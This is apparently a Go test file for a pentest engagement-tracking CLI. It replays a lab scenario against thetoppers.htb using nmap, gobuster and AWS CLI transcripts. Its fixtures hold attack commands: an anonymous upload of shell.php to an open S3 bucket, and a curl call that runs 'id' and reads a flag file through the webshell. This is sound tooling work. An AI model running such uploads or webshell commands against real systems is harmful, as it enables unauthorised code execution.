package cli_test

import (
	"bytes"
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/Kontses/rakos/internal/cli"
	"github.com/Kontses/rakos/internal/store"
	"github.com/Kontses/rakos/internal/ui"
)

func TestV101TheToppersFullEngagementScenario(t *testing.T) {
	wsDir := t.TempDir()
	dbPath := filepath.Join(wsDir, "engagement.db")
	_ = runCLI(t, dbPath, "init", wsDir)

	// 1. Καταγραφή ενός stale host (10.129.143.33) και του ενεργού host (10.129.179.48 / thetoppers.htb)
	staleNmap := "# Nmap 7.94 scan initiated\nNmap scan report for 10.129.143.33\n22/tcp open ssh OpenSSH 8.2p1\n# Nmap done at Sun Dec 6 -- 1 IP address (1 host up) scanned\n"
	stalePath := filepath.Join(wsDir, "recon", "stale.nmap")
	if err := os.WriteFile(stalePath, []byte(staleNmap), 0o644); err != nil {
		t.Fatal(err)
	}
	_ = runCLI(t, dbPath, "ingest", stalePath)

	// 2. Dedupe Evidence: Το recon/all_ports.txt ξαναγράφεται 5 φορές με διαφορετικό timestamp.
	// Πρέπει να καταλήξει σε 1 εγγραφή evidence για το all_ports.txt αντί για 5!
	allPortsPath := filepath.Join(wsDir, "recon", "all_ports.txt")
	for iter := 1; iter <= 5; iter++ {
		nmapContent := fmt.Sprintf("# Nmap 7.94 scan initiated iter %d\nNmap scan report for thetoppers.htb (10.129.179.48)\n22/tcp open ssh OpenSSH 8.2p1\n80/tcp open http Apache httpd 2.4.41\n# Nmap done at Mon Dec 7 00:0%d:00 -- 1 IP address (1 host up) scanned\n", iter, iter)
		if err := os.WriteFile(allPortsPath, []byte(nmapContent), 0o644); err != nil {
			t.Fatal(err)
		}
		_ = runCLI(t, dbPath, "ingest", allPortsPath)
	}

	// 3. Empty Scan Warning: nmap με URL αντί για IP ("0 hosts scanned") -> προειδοποίηση χωρίς ρύπανση του evidence!
	emptyScanPath := filepath.Join(wsDir, "recon", "s3-all_ports.txt")
	emptyNmap := "# Nmap 7.94 scan initiated\nWARNING: No targets were specified, so 0 hosts scanned.\n# Nmap done at Mon Dec 7 -- 0 IP addresses (0 hosts up) scanned in 0.05 seconds\n"
	if err := os.WriteFile(emptyScanPath, []byte(emptyNmap), 0o644); err != nil {
		t.Fatal(err)
	}
	var outBuf, errBuf bytes.Buffer
	app := cli.NewApp(&outBuf, &errBuf)
	if err := app.Run(context.Background(), []string{"--db", dbPath, "ingest", emptyScanPath}); err != nil {
		t.Fatalf("ingest empty scan failed: %v", err)
	}
	if !strings.Contains(errBuf.String(), "[WARN]") || !strings.Contains(errBuf.String(), "0 hosts scanned") {
		t.Fatalf("expected [WARN] on 0 hosts scanned, got stderr: %s", errBuf.String())
	}

	// Έλεγχος ότι έχουμε μόνο 2 evidence records μέχρι στιγμής (1 stale.nmap + 1 deduped all_ports.txt, 0 από το empty scan!)
	stCheck, err := store.Open(dbPath)
	if err != nil {
		t.Fatal(err)
	}
	statsBeforeS3, _ := stCheck.Stats(context.Background())
	_ = stCheck.Close()
	if statsBeforeS3.TotalEvidence != 2 {
		t.Fatalf("expected 2 evidence records (stale + deduped all_ports, excluding empty scan), got %d", statsBeforeS3.TotalEvidence)
	}

	// 4. Gobuster VHost output -> ανακαλύπτει το s3.thetoppers.htb και το συνδέει αυτόματα στον 10.129.179.48!
	gbFile := filepath.Join(wsDir, "recon", "gobuster_vhost.txt")
	gbOut := "Found: s3.thetoppers.htb Status: 200 [Size: 145]\n"
	if err := os.WriteFile(gbFile, []byte(gbOut), 0o644); err != nil {
		t.Fatal(err)
	}
	_ = runCLI(t, dbPath, "ingest", gbFile)

	hostsOut := runCLI(t, dbPath, "hosts")
	if !strings.Contains(hostsOut, "s3.thetoppers.htb") {
		t.Fatalf("expected s3.thetoppers.htb automatically linked to parent host 10.129.179.48:\n%s", hostsOut)
	}

	// 5. AWS CLI transcripts: bucket listing + unauthenticated shell.php upload -> READ, WRITE + CRITICAL finding!
	awsLsLog := filepath.Join(wsDir, "recon", "cmd_aws_20261207_000100.log")
	awsLsContent := "# rakos-cmd: aws s3 ls s3://thetoppers.htb --endpoint-url http://s3.thetoppers.htb --no-sign-request\n" +
		"                           PRE images/\n" +
		"2026-12-07 00:00:10        192 .htaccess\n" +
		"2026-12-07 00:00:10      11322 index.php\n"
	_ = os.WriteFile(awsLsLog, []byte(awsLsContent), 0o600)

	awsCpLog := filepath.Join(wsDir, "recon", "cmd_aws_20261207_000130.log")
	awsCpContent := "# rakos-cmd: aws s3 cp exploits/shell.php s3://thetoppers.htb/shell.php --endpoint-url http://s3.thetoppers.htb --no-sign-request\n" +
		"upload: exploits/shell.php to s3://thetoppers.htb/shell.php\n"
	_ = os.WriteFile(awsCpLog, []byte(awsCpContent), 0o600)

	_ = runCLI(t, dbPath, "ingest", filepath.Join(wsDir, "recon"))

	findingsOut := runCLI(t, dbPath, "findings")
	if !strings.Contains(findingsOut, "Unauthenticated S3 Bucket Listing") || !strings.Contains(findingsOut, "CRITICAL") {
		t.Fatalf("expected S3 anonymous listing & CRITICAL write findings:\n%s", findingsOut)
	}

	// 6. Webshell RCE transcript (`id` + 32-hex flag χωρίς αρχείο flag.txt στο δίσκο!) -> suggest + accept
	rceTranscript := filepath.Join(wsDir, "recon", "cmd_curl_20261207_000200.log")
	rceContent := "# rakos-cmd: curl -s http://thetoppers.htb/shell.php?cmd=id;cat+../flag.txt\n" +
		"uid=33(www-data) gid=33(www-data) groups=33(www-data)\n" +
		"a980d99281a28d638ac68b9bf9453c2b\n"
	_ = os.WriteFile(rceTranscript, []byte(rceContent), 0o600)

	sugOut := runCLI(t, dbPath, "suggest")
	if !strings.Contains(sugOut, "USER_SHELL") || !strings.Contains(sugOut, "www-data") || !strings.Contains(sugOut, "a980d9...3c2b") {
		t.Fatalf("expected both USER_SHELL (www-data) and 32-hex flag in suggest output:\n%s", sugOut)
	}

	_ = runCLI(t, dbPath, "accept", "--all", "--target", "10.129.179.48")

	// 7. Δοκιμή χειροκίνητων εντολών `add vhost`, `add finding --cwe`, και `host rm` (αφαίρεση stale 10.129.143.33)
	_ = runCLI(t, dbPath, "add", "vhost", "--name", "admin.thetoppers.htb", "--host", "10.129.179.48", "--port", "80")
	_ = runCLI(t, dbPath, "add", "finding", "--host", "10.129.179.48", "--title", "S3 Webroot RCE Chain", "--category", "VULN", "--severity", "critical", "--cwe", "CWE-284")
	_ = runCLI(t, dbPath, "host", "rm", "10.129.143.33")

	finalHosts := runCLI(t, dbPath, "hosts")
	if strings.Contains(finalHosts, "10.129.143.33") {
		t.Fatalf("stale host 10.129.143.33 should have been pruned:\n%s", finalHosts)
	}
	if !strings.Contains(finalHosts, "10.129.179.48") || !strings.Contains(finalHosts, "USER_SHELL") || !strings.Contains(finalHosts, "admin.thetoppers.htb") {
		t.Fatalf("expected active host 10.129.179.48 with USER_SHELL and VHosts:\n%s", finalHosts)
	}

	// Επιβεβαίωση ότι το Graph UI Inspector του 10.129.179.48 εμφανίζει το S3 bucket με "READ, WRITE" permissions
	stFinal, err := store.Open(dbPath)
	if err != nil {
		t.Fatal(err)
	}
	defer stFinal.Close()

	hNode, err := stFinal.GetNodeByCanonicalKey(context.Background(), "host:10.129.179.48")
	if err != nil {
		t.Fatal(err)
	}
	detail, err := ui.GetNodeInspectorDetail(context.Background(), stFinal, hNode.ID, false)
	if err != nil {
		t.Fatal(err)
	}
	hasMergedS3Bucket := false
	for _, ep := range detail.Endpoints {
		if ep.Label == "s3://thetoppers.htb" && ep.Perms == "READ, WRITE" {
			hasMergedS3Bucket = true
		}
	}
	if !hasMergedS3Bucket {
		t.Fatalf("expected s3://thetoppers.htb with merged 'READ, WRITE' in UI Host Inspector, got endpoints: %+v", detail.Endpoints)
	}
}
